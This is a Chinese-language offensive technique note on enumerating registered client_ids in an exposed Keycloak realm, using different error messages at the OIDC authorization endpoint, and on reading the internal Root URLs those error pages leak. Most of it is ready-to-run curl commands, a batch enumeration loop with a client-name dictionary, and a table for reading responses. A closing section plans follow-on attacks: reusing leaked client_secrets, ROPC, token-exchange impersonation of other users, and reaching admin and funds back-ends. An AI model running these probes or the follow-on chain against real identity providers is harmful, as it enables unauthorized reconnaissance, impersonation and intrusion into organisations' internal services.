# Keycloak OIDC 授权端点 client_id 枚举 oracle + Root URL 泄露

## 0. 适用面

任何对外暴露的 Keycloak realm。授权端点是未认证可访问的（这是 OIDC 的设计前提），
而 Keycloak 对 client_id 的两种失败返回了**不同错误文案**，且错误页带「« Back to Application」链接
（内容 = 该 client 配置的 Root URL / baseUrl）。于是：

- 能枚举 realm 内注册了哪些 client_id；
- 能读出这些 client 配置的内部服务地址（常常是 internal.* 内网域名、后台域、ArgoCD 等）；
- 能判定某 redirect_uri 是否为该 client 的精确注册回调。

端点：
```
https://<keycloak-host>/realms/<realm>/protocol/openid-connect/auth
# Keycloak < 17（quarkus 之前的 wildfly 发行版）路径带 /auth 前缀：
https://<keycloak-host>/auth/realms/<realm>/protocol/openid-connect/auth
```
realm 获取：业务前端登录跳转的 `?iss=https://<host>/realms/<realm>`，
或直接 `GET /realms/<realm>/.well-known/openid-configuration`。

## 1. 步骤

### 1.1 阴性基线（必做）

```bash
K=https://<keycloak-host>; R=<realm>
curl -sk --noproxy '*' -o neg.html -w '%{http_code} %{size_download}\n' \
  "$K/realms/$R/protocol/openid-connect/auth?client_id=bogusclient123&redirect_uri=https%3A%2F%2Fx.example%2Fcb&response_type=code&scope=openid&prompt=none"
grep -o 'Client not found.' neg.html
```
期望：`HTTP 400`，页面 `id="kc-error-message"` 正文 `Client not found.`。
这一步同时验证「realm 名正确 + 端点未被边缘/代理接管」。

### 1.2 单条阳性 + 读 Root URL

```bash
curl -sk --noproxy '*' -o pos.html -w '%{http_code} %{size_download}\n' \
  "$K/realms/$R/protocol/openid-connect/auth?client_id=argocd&redirect_uri=https%3A%2F%2Fx.example%2Fcb&response_type=code&scope=openid&prompt=none"
grep -oE 'backToApplication" href="[^"]+"' pos.html
```
期望：`HTTP 400` + `Invalid parameter: redirect_uri`，并回显
`<a id="backToApplication" href="https://<internal-service>">« Back to Application</a>`。

### 1.3 字典批量枚举

```bash
cat > clients.txt <<'EOF'
account
account-console
admin-cli
security-admin-console
broker
realm-management
bo
backoffice
admin
argocd
grafana
superset
d-superset
middlelayer
casino-rewards
web-<product>
<frontend-client-name>
EOF

while read -r c; do
  body=$(curl -sk --noproxy '*' -m 15 \
    "$K/realms/$R/protocol/openid-connect/auth?client_id=$c&redirect_uri=https%3A%2F%2Fx.example%2Fcb&response_type=code&scope=openid&prompt=none")
  case "$body" in
    *"Client not found."*)               : ;;
    *"Invalid parameter: redirect_uri"*) echo "EXISTS $c  $(echo "$body" | grep -oE 'backToApplication" href="[^"]+"' | head -1)" ;;
    *)                                   echo "OTHER  $c  $(echo "$body" | grep -oE 'Bearer-only[^<]*' | head -1)" ;;
  esac
  sleep 0.5
done < clients.txt
```

### 1.4 回调精确注册判定

对已存在 client，把它真实 Root URL 下的回调（如 `/auth/callback`）作为 redirect_uri：

```bash
curl -sk --noproxy '*' -o /dev/null -D - \
  "$K/realms/$R/protocol/openid-connect/auth?client_id=argocd&redirect_uri=https%3A%2F%2F<root-url>%2Fauth%2Fcallback&response_type=code&scope=openid&prompt=none" | head -5
```
- `302 Location: https://<root-url>/auth/callback?error=login_required&iss=https://<keycloak>/realms/<realm>`
  → 精确注册（无会话时 prompt=none 必然 login_required）；
- 换成其它 redirect_uri 一律 `400 Invalid parameter: redirect_uri`。
两相对照即坐实该 client 的回调契约。

## 2. 判据速查

| 现象 | 结论 |
|---|---|
| 400 `Client not found.` | client_id 不存在（阴性基线） |
| 400 `Invalid parameter: redirect_uri` + backToApplication href | client 存在；href = Root URL |
| 403 `Bearer-only applications are not allowed to initiate browser login` | client 存在但 bearer-only（broker / realm-management），无 Root URL |
| 302 到 redirect_uri 带 `error=login_required&iss=...` | client 存在且该 redirect_uri 为精确注册值 |
| 404 `Realm does not exist` | realm 名错 |
| 302 cloudflareaccess.com / TLS 失败 | 前面有 Cloudflare Access / mTLS，需先绕边缘 |

## 3. 失败常见原因

1. **走了系统代理**：所有响应变成同一个 CDN/WAF 边缘页或 502，判定全乱。必须 `--noproxy '*'`。
2. **路径少了 `/auth`**：Keycloak < 17 需要 `/auth/realms/...`；新版才有 `/realms/...`。
3. **realm 写错**：先打 `.well-known/openid-configuration` 校验。
4. **redirect_uri 忘了 URL-encode**：查询串里的 `&` 被截断，会退化成畸形参数，看起来像「不存在」。
5. **前端 client 的名字不是猜的**：从业务前端 bundle、APK、登录跳转的 `client_id=` 里 grep，命中率远高于盲猜。

## 4. 这条情报怎么用

- 枚举出的 client_id 是后续攻击的「用户名表」：
  - 去撞历史泄露的 `client_secret`（dev .env / Vite 任意文件读 / git / CI），命中即
    `grant_type=client_credentials` 换服务账号 access_token（可能带 bo-admin 角色）；
  - 公开前端 client 若开了 Direct Access Grant，可 ROPC 取 token，再试 token-exchange
    `requested_subject=<用户名>` 冒充他人；
  - bearer-only client（broker / realm-management）提示存在身份联邦或管理面。
- 泄露的 Root URL 直接给出内部服务域名（ArgoCD / backoffice / 管理台），
  为「历史漏洞 → 拿凭据 → 进后台/打资金面」提供落点。
- 本条仅信息泄露，不直接给凭据；危害评级取决于后续能否拿到 client_secret 或后台账号。
